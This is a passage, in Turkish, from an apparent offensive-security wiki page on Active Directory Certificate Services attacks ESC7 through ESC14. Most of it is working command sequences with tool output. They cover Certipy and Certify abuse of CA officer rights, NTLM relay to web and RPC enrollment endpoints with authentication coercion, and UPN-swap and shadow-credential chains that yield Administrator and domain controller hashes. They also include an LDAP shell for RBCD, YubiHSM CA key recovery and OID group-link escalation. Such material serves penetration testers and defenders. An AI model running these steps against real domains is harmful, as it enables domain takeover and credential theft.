Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

**`SubCA`** şablonu, `-enable-template` parametresiyle CA üzerinde **etkinleştirilebilir** . Varsayılan olarak `SubCA` şablonu etkindir.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Bu saldırı için ön koşulları yerine getirdiysek, **`SubCA` şablonuna dayalı bir sertifika isteyerek** başlayabiliriz.

**Bu istek reddedilecek**, ancak özel anahtarı kaydedip istek kimliğini not edeceğiz.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

**`Manage CA` ve `Manage Certificates`** haklarımızla, başarısız olan sertifika isteğini `ca` komutunu ve `-issue-request <request ID>` parametresini kullanarak **verebiliriz** .

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Son olarak, verilen sertifikayı `req` komutunu ve `-retrieve <request ID>` parametresini kullanarak **alabiliriz** .

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Saldırı 3 – Manage Certificates Uzantısının Kötüye Kullanımı (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Açıklama

Klasik ESC7 kötüye kullanımlarına (EDITF özniteliklerini etkinleştirme veya bekleyen istekleri onaylama) ek olarak, **Certify 2.0** , Enterprise CA üzerinde yalnızca *Manage Certificates* (diğer adıyla **Certificate Manager / Officer**) rolünü gerektiren yepyeni bir saldırı olanağını ortaya çıkardı.<sup>[[3]](#references)</sup>

`ICertAdmin::SetExtension` RPC yöntemi, *Manage Certificates* yetkisine sahip herhangi bir sorumlu tarafından yürütülebilir.  Yöntem geleneksel olarak meşru CA'lar tarafından **bekleyen** isteklerin uzantılarını güncellemek için kullanılırken, bir saldırgan bu yöntemi kötüye kullanarak onay bekleyen bir isteğe ***varsayılan olmayan* bir sertifika uzantısı** (örneğin `1.1.1.1` gibi özel bir *Sertifika Verme İlkesi* OID'si) ekleyebilir.

Hedeflenen şablon bu uzantı için **varsayılan bir değer tanımlamadığından**, istek sonunda verildiğinde CA, saldırganın denetimindeki değerin üzerine yazmaz.  Dolayısıyla ortaya çıkan sertifika, saldırganın seçtiği ve şunları sağlayabilecek bir uzantı içerir:

* Diğer savunmasız şablonların Uygulama / Verme İlkesi gereksinimlerini karşılayabilir (yetki yükseltmeye yol açar).
* Sertifikaya üçüncü taraf sistemlerde beklenmedik güven sağlayan ek EKU'lar veya ilkeler ekleyebilir.

Kısacası, daha önce ESC7'nin “daha az güçlü” tarafı olarak görülen *Manage Certificates* , artık CA yapılandırmasına dokunmadan veya daha kısıtlayıcı *Manage CA* hakkını gerektirmeden tam yetki yükseltme ya da uzun süreli kalıcılık için kullanılabilir.

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Certify 2.0 ile bu olanağın kötüye kullanılması

1. ***Beklemede* kalacak bir sertifika isteği gönderin.**  Bu, yönetici onayı gerektiren bir şablonla sağlanabilir:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. Yeni `manage-ca` komutunu kullanarak **bekleyen isteğe özel bir uzantı ekleyin** :
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *Şablon *Certificate Issuance Policies* uzantısını zaten tanımlamıyorsa, yukarıdaki değer sertifika verildikten sonra da korunur.*

3. **İsteği verin** (rolünüzde ayrıca *Manage Certificates* onay hakları varsa) veya bir operatörün onaylamasını bekleyin.  Sertifika verildikten sonra indirin:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Ortaya çıkan sertifika artık kötü amaçlı verme ilkesi OID'sini içerir ve sonraki saldırılarda (ör. ESC13, etki alanında yetki yükseltme vb.) kullanılabilir.

> NOT:  Aynı saldırı, `ca` komutu ve `-set-extension` parametresi aracılığıyla Certipy ≥ 4.7 ile de gerçekleştirilebilir.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>AD CS HTTP Uç Noktalarına NTLM Aktarımı – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Açıklama

> [!TIP]
>  **AD CS'nin kurulu** olduğu ortamlarda, **savunmasız bir web kaydı uç noktası** varsa ve **etki alanı bilgisayarlarının kayıt olmasına ve istemci kimlik doğrulamasına** izin veren en az bir **sertifika şablonu yayımlanmışsa** (varsayılan **`Machine`** şablonu gibi), yazdırma birimi hizmeti etkin olan **herhangi bir bilgisayarın bir saldırgan tarafından ele geçirilmesi mümkün hale gelir**!

AD CS, yöneticilerin yükleyebileceği ek sunucu rolleri aracılığıyla kullanıma sunulan çeşitli **HTTP tabanlı kayıt yöntemlerini** destekler. HTTP tabanlı sertifika kaydına yönelik bu arayüzler, **NTLM geçiş saldırılarına** karşı savunmasızdır. Bir saldırgan, **ele geçirilmiş bir makineden, gelen NTLM üzerinden kimlik doğrulaması yapan herhangi bir AD hesabını taklit edebilir**. Saldırgan, kurban hesabını taklit ederken bu web arayüzlerine erişerek **`User` veya `Machine` sertifika şablonlarını kullanarak istemci kimlik doğrulama sertifikası isteyebilir**.

- **Web kayıt arayüzü** (`http://<caserver>/certsrv/` adresinde kullanılabilen eski bir ASP uygulaması), varsayılan olarak yalnızca HTTP kullanır ve bu da NTLM geçiş saldırılarına karşı koruma sağlamaz. Ayrıca, Authorization HTTP üstbilgisi üzerinden yalnızca NTLM kimlik doğrulamasına açıkça izin verir; bu nedenle Kerberos gibi daha güvenli kimlik doğrulama yöntemleri kullanılamaz.
- **Sertifika Kayıt Hizmeti** (CES), **Sertifika Kayıt İlkesi** (CEP) Web Hizmeti ve **Ağ Cihazı Kayıt Hizmeti** (NDES), varsayılan olarak Authorization HTTP üstbilgisi üzerinden negotiate kimlik doğrulamasını destekler. Negotiate kimlik doğrulaması hem Kerberos'u hem de **NTLM'yi** **destekler** ; bu da saldırganın geçiş saldırıları sırasında kimlik doğrulamayı **NTLM'ye düşürmesine** olanak tanır. Bu web hizmetlerinde varsayılan olarak HTTPS etkin olsa da HTTPS tek başına **NTLM geçiş saldırılarına karşı koruma sağlamaz**. HTTPS hizmetlerini NTLM geçiş saldırılarından korumak, yalnızca HTTPS'nin kanal bağlamayla birlikte kullanılmasıyla mümkündür. Ne yazık ki AD CS, kanal bağlama için gereken IIS üzerindeki Kimlik Doğrulaması için Genişletilmiş Koruma'yı etkinleştirmez.<sup>[[6]](#references)</sup>

NTLM geçiş saldırılarında yaygın bir **sorun** , **NTLM oturumlarının kısa sürmesi** ve saldırganın **NTLM imzalaması gerektiren** hizmetlerle etkileşim kuramamasıdır.

Bununla birlikte, kullanıcı için sertifika edinmek üzere NTLM geçiş saldırısından yararlanılarak bu kısıtlama aşılabilir; çünkü oturumun süresini sertifikanın geçerlilik süresi belirler ve sertifika, **NTLM imzalamasını zorunlu tutan** hizmetlerde kullanılabilir. Çalınmış bir sertifikanın nasıl kullanılacağına ilişkin yönergeler için bkz.:


{{#ref}}
account-persistence.md
{{#endref}}

NTLM geçiş saldırılarının bir başka kısıtlaması, **kurban hesabının saldırganın denetimindeki bir makinede kimlik doğrulaması yapması gerektiğidir**. Saldırgan ya bekleyebilir ya da bu kimlik doğrulamayı **zorlamaya** çalışabilir:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Kötüye kullanma**

[**Certify**](https://github.com/GhostPack/Certify)’nin `cas` komutu, **etkin HTTP AD CS uç noktalarını** listeler:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

`msPKI-Enrollment-Servers` özelliği, kurumsal Sertifika Yetkilileri (CA'lar) tarafından Sertifika Kayıt Hizmeti (CES) uç noktalarını depolamak için kullanılır. Bu uç noktalar, **Certutil.exe** aracı kullanılarak ayrıştırılıp listelenebilir:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Certify ile kötüye kullanma

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>[Certipy](https://github.com/ly4k/Certipy) ile kötüye kullanma

Certipy, sertifika isteğini varsayılan olarak `Machine` veya `User` şablonuna göre yapar; hangisinin kullanılacağı, geçiş yapılan hesap adının `$` ile bitip bitmediğine bağlıdır. Alternatif bir şablon belirtmek için `-template` parametresi kullanılabilir.

Kimlik doğrulamayı zorlamak için [PetitPotam](https://github.com/ly4k/PetitPotam) gibi bir teknik kullanılabilir. Etki alanı denetleyicileri söz konusu olduğunda `-template DomainController` belirtilmelidir.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Güvenlik Uzantısı Yok - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Açıklama

**`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) değeri, **`msPKI-Enrollment-Flag`** için ESC9 olarak anılır ve sertifikadan `szOID_NTDS_CA_SECURITY_EXT` SID uzantısını çıkarır. Eski ESC9 örnekleri, KDC uyumluluk davranışına (`StrongCertificateBindingEnforcement=1`) veya ayrı bir zayıf Schannel eşleme yoluna dayanır. `1` değeri **geçmişten kalma bir uyumluluk ayarıdır**; güncel varsayılan değildir: Microsoft, KDC geçersiz kılma ayarının 9 Eylül 2025 tarihli Windows güvenlik güncelleştirmesiyle desteklenmesinin sona erdiğini belirtiyor. Eski bir yöntemi uygulamadan önce hedefin gerçek güncelleştirme durumunu ve kimlik doğrulama uç noktasını kontrol edin.<sup>[[7]](#references)</sup> Bkz. [Microsoft'un dağıtım yönergeleri](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Bu bayrağın ayarının önem kazandığı koşullar şunlardır:

- Eski ve uyumlu bir KDC'de etkin sertifika bağlama ilkesi eşlemeye izin verir; alternatif olarak, Schannel uç noktası `CertificateMappingMethods` bit `0x4` aracılığıyla UPN eşlemesini ayrıca etkinleştirir.
- Sertifika, `msPKI-Enrollment-Flag` ayarı içinde `CT_FLAG_NO_SECURITY_EXTENSION` bayrağıyla işaretlenmiştir.
- Sertifikada herhangi bir istemci kimlik doğrulama EKU'su belirtilmiştir.
- Başka bir hesabı ele geçirmek amacıyla herhangi bir hesap üzerinde `GenericWrite` izinleri mevcuttur.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Kötüye Kullanım Senaryosu

`John@corp.local` kullanıcısının `Jane@corp.local` üzerinde `GenericWrite` izinlerine sahip olduğunu ve amacın `Administrator@corp.local` hesabını ele geçirmek olduğunu varsayalım. `Jane@corp.local` kullanıcısının kayıt olmasına izin verilen `ESC9` sertifika şablonunda, `msPKI-Enrollment-Flag` ayarı içinde `CT_FLAG_NO_SECURITY_EXTENSION` bayrağı yapılandırılmıştır.

Öncelikle, `John`'un `GenericWrite` izni sayesinde Shadow Credentials kullanılarak `Jane`'in özeti alınır:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Ardından, `Jane`'in `userPrincipalName` değeri, etki alanı kısmı `@corp.local` bilerek çıkarılarak `Administrator` olarak değiştirilir:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

`Administrator@corp.local` değeri, `Administrator`'ın `userPrincipalName` değeri olarak hâlâ farklı olduğundan bu değişiklik kısıtlamaları ihlal etmez.

Bunun ardından, güvenlik açığı olduğu işaretlenen `ESC9` sertifika şablonundan `Jane` adına sertifika istenir:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Sertifikanın `userPrincipalName` değerinin herhangi bir “nesne SID'si” olmadan `Administrator` değerini yansıttığı görülür.

Daha sonra `Jane`'in `userPrincipalName` değeri, özgün değeri olan `Jane@corp.local` olarak geri alınır:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Düzenlenen sertifikayla kimlik doğrulamaya çalışıldığında artık `Administrator@corp.local` hesabının NT özeti elde edilir. Sertifikada etki alanı belirtilmediğinden komutun `-domain <domain>` içermesi gerekir:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Zayıf Sertifika Eşlemeleri - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Açıklama

ESC10 kapsamında genellikle iki ayrı sertifika eşleme ilkesi ele alınır. İlgili kimlik doğrulamayı gerçekten gerçekleştiren uç noktadaki ayarı inceleyin:

- Schannel'deki `CertificateMappingMethods`, `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` altında uygulama sunucusunda TLS istemci sertifikası eşlemesini denetler. UPN biti `0x4`'tür; güncelleştirilmiş sistemlerde varsayılan değer `0x18` (`0x8 | 0x10`) olur.
- `StrongCertificateBindingEnforcement` KDC ayarı, `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` altında Kerberos sertifika bağlama uyumluluğunu tarihsel olarak denetliyordu. `1` değeri günümüzde güvenilir bir varsayılan değildir ve Microsoft, 9 Eylül 2025 tarihli Windows güvenlik güncellemesiyle bu geçersiz kılma ayarına yönelik desteği sona erdirmiştir. Bu ayarın durumu tek başına Schannel'ın UPN eşlemesini açıklamaz.<sup>[[7]](#references)</sup>

**Durum 1**

Geçmişte, eski bir KDC `StrongCertificateBindingEnforcement=0` ayarını dikkate aldığında; bu geçersiz kılma ayarı güncel yamalı sistemlerde artık desteklenmediğinden güncelleme düzeyini doğrulayın.

**Durum 2**

Schannel istemci sertifikası uç noktasında `CertificateMappingMethods` ayarının UPN biti (`0x4`) etkin olduğunda. Bu, KDC güçlü bağlama zorlamasından ayrı bir ayardır ve eşlenmiş hesap özniteliği üzerinde etkin denetimin yanı sıra kaydedilebilir bir istemci kimlik doğrulama sertifikası gerektirir.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Kötüye Kullanım Durumu 1

KDC'nin hâlâ `StrongCertificateBindingEnforcement=0` ayarını dikkate aldığı eski bir dağıtımda, bir hesabın `userPrincipalName` özniteliğini denetlemek, başka bir hesaba yönelik zayıf eşleme yolunun bir parçası olabilir. Gerekli sertifika kaydı, eşleme, hedef kimlik ve başarılı kimlik doğrulama ayrı ayrı kontrol edilmelidir; tek başına bir `GenericWrite` ACE'si veya kayıt defteri değeri hesabın ele geçirildiğini göstermez.

Örneğin, `Jane@corp.local` üzerinde `GenericWrite` izinlerine sahip olan bir saldırgan, `Administrator@corp.local` hesabını ele geçirmeyi hedefler. Yöntem ESC9'a benzer ve herhangi bir sertifika şablonunun kullanılmasına olanak tanır.

Öncelikle, `Jane`'in karması `GenericWrite` izninden yararlanılarak Shadow Credentials aracılığıyla alınır.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Ardından, kısıtlama ihlalini önlemek için `@corp.local` kısmı bilerek atlanarak `Jane`'in `userPrincipalName` özniteliği `Administrator` olarak değiştirilir.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Daha sonra, varsayılan `User` şablonu kullanılarak `Jane` adına istemci kimlik doğrulamayı etkinleştiren bir sertifika istenir.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Ardından `Jane`'in `userPrincipalName` özniteliği özgün değeri olan `Jane@corp.local` olarak geri alınır.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Elde edilen sertifikayla kimlik doğrulaması, `Administrator@corp.local` hesabının NT karmasını verir. Sertifikada etki alanı bilgisi bulunmadığından komutta etki alanının belirtilmesi gerekir.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Kötüye Kullanım Durumu 2

`CertificateMappingMethods` ayarı `UPN` bit bayrağını (`0x4`) içeriyorsa, `GenericWrite` izinlerine sahip A hesabı, `userPrincipalName` özelliği bulunmayan tüm B hesaplarını (makine hesapları ve yerleşik etki alanı yöneticisi `Administrator` dâhil) ele geçirebilir.

Buradaki amaç, `DC$@corp.local` hesabını ele geçirmektir. Bunun için önce `GenericWrite` izninden yararlanılarak Shadow Credentials aracılığıyla `Jane`'in karması alınır.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Ardından `Jane`'in `userPrincipalName` özniteliği `DC$@corp.local` olarak ayarlanır.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Varsayılan `User` şablonu kullanılarak `Jane` adına istemci kimlik doğrulama sertifikası istenir.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Bu işlemden sonra `Jane`'in `userPrincipalName` özniteliği özgün değerine döndürülür.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Schannel aracılığıyla kimlik doğrulamak için Certipy'nin `-ldap-shell` seçeneği kullanılır; kimlik doğrulamanın `u:CORP\DC$` olarak başarılı olduğu belirtilir.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

LDAP kabuğunda `set_rbcd` gibi komutlar, Kaynak Tabanlı Kısıtlı Yetkilendirme (RBCD) saldırılarını mümkün kılar ve etki alanı denetleyicisinin ele geçirilmesine yol açabilir.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Bu güvenlik açığı, `userPrincipalName` değeri olmayan veya bu değer `sAMAccountName` ile eşleşmeyen tüm kullanıcı hesapları için de geçerlidir. Varsayılan olarak `userPrincipalName` değeri bulunmayan ve yüksek LDAP ayrıcalıklarına sahip olan `Administrator@corp.local` hesabı başlıca hedeflerden biridir.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>NTLM'yi ICPR'ye aktarma - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Açıklama

CA Sunucusu `IF_ENFORCEENCRYPTICERTREQUEST` ile yapılandırılmamışsa RPC hizmeti üzerinden imza olmadan NTLM aktarma saldırıları gerçekleştirilebilir. [Başvuru burada](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

`certipy` kullanarak `Enforce Encryption for Requests` seçeneğinin devre dışı olup olmadığını numaralandırabilirsiniz. certipy, `ESC11` güvenlik açıklarını gösterir.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Kötüye Kullanım Senaryosu

Bir aktarma sunucusu kurmanız gerekir:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Not: Etki alanı denetleyicileri için DomainController'da `-template` belirtmeliyiz.

Ya da [impacket'in sploutchy çatalını](https://github.com/sploutchy/impacket) kullanabilirsiniz:

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>YubiHSM ile ADCS CA'ya kabuk erişimi - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Açıklama

Yöneticiler, Sertifika Yetkilisini sertifikaları "Yubico YubiHSM2" gibi harici bir aygıtta depolayacak şekilde yapılandırabilir.

USB aygıtı CA sunucusuna bir USB bağlantı noktası üzerinden bağlanırsa veya CA sunucusu sanal makine olduğunda bir USB aygıt sunucusu kullanılırsa, Anahtar Depolama Sağlayıcısının YubiHSM'de anahtar oluşturup kullanabilmesi için bir kimlik doğrulama anahtarı (bazen "parola" olarak anılır) gerekir.

Bu anahtar/parola, kayıt defterinde `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` düz metin olarak saklanır.

Başvuru [burada](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Kötüye Kullanım Senaryosu

CA'nın özel anahtarı fiziksel bir USB aygıtında saklanıyorsa, kabuk erişimi elde ettiğinizde anahtarı kurtarmanız mümkündür.

Öncelikle CA sertifikasını (bu herkese açıktır) edinmeniz, ardından şunları yapmanız gerekir:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Son olarak, CA sertifikasını ve özel anahtarını kullanarak rastgele bir yeni sertifika oluşturmak için certutil `-sign` komutunu kullanın.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>OID Grup Bağlantısının Kötüye Kullanımı - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Açıklama

`msPKI-Certificate-Policy` özniteliği, sertifika şablonuna bir sertifika verme ilkesi eklenmesini sağlar. Verme ilkelerinden sorumlu `msPKI-Enterprise-Oid` nesneleri, PKI OID kapsayıcısının Yapılandırma Adlandırma Bağlamında (CN=OID,CN=Public Key Services,CN=Services) bulunabilir. Bir ilke, bu nesnenin `msDS-OIDToGroupLink` özniteliği kullanılarak bir AD grubuna bağlanabilir. Böylece sistem, sertifikayı sunan bir kullanıcıyı söz konusu grubun üyesiymiş gibi yetkilendirebilir. [Başvuru burada](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Başka bir deyişle, bir kullanıcının sertifika kaydetme izni varsa ve sertifika bir OID grubuna bağlıysa, kullanıcı bu grubun ayrıcalıklarını devralabilir.

OIDToGroupLink'i bulmak için [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) kullanın:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Kötüye Kullanım Senaryosu

Kullanıcı izinlerini bulmak için `certipy find` veya `Certify.exe find /showAllPermissions` kullanabilirsiniz.

`John` kullanıcısının `VulnerableTemplate` şablonuna kayıt izni varsa, kullanıcı `VulnerableGroup` grubunun ayrıcalıklarını devralabilir.

Tek yapması gereken şablonu belirtmektir; OIDToGroupLink haklarına sahip bir sertifika alacaktır.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Açık Sertifika Eşleme Suiistimali — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Açıklama

https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping adresindeki açıklama son derece kapsamlı. Aşağıda özgün metinden bir alıntı yer alıyor.<sup>[[14]](#references)</sup>

ESC14, öncelikle Active Directory kullanıcı veya bilgisayar hesaplarındaki `altSecurityIdentities` özniteliğinin kötüye kullanılması ya da güvenli olmayan biçimde yapılandırılması yoluyla ortaya çıkan "zayıf açık sertifika eşleme" güvenlik açıklarını ele alır. Bu çok değerli öznitelik, yöneticilerin kimlik doğrulama amacıyla X.509 sertifikalarını bir AD hesabıyla manuel olarak ilişkilendirmesine olanak tanır. Bu açık eşlemeler doldurulduğunda, genellikle sertifikanın SAN alanındaki UPN'lere veya DNS adlarına ya da `szOID_NTDS_CA_SECURITY_EXT` güvenlik uzantısına gömülü SID'ye dayanan varsayılan sertifika eşleme mantığını geçersiz kılabilir.

Bir sertifikayı tanımlamak için `altSecurityIdentities` özniteliğinde kullanılan dize değeri çok geniş kapsamlıysa, kolayca tahmin edilebiliyorsa, benzersiz olmayan sertifika alanlarına dayanıyorsa veya kolayca taklit edilebilen sertifika bileşenlerini kullanıyorsa eşleme "zayıf" sayılır. Bir saldırgan, ayrıcalıklı bir hesap için zayıf biçimde tanımlanmış böyle bir açık eşlemeyle öznitelikleri eşleşen bir sertifika edinebilir veya oluşturabilirse, bu sertifikayı söz konusu hesap olarak kimlik doğrulaması yapmak ve o hesabı taklit etmek için kullanabilir.

Potansiyel olarak zayıf `altSecurityIdentities` eşleme dizelerine örnekler:

- Yalnızca yaygın bir Subject Common Name (CN) üzerinden eşleme: ör. `X509:<S>CN=SomeUser`. Saldırgan, daha az güvenli bir kaynaktan bu CN'ye sahip bir sertifika edinebilir.
- Belirli bir seri numarası veya konu anahtarı tanımlayıcısı gibi ek bir niteleme olmaksızın aşırı genel Issuer Distinguished Name (DN) veya Subject DN değerleri kullanmak: ör. `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
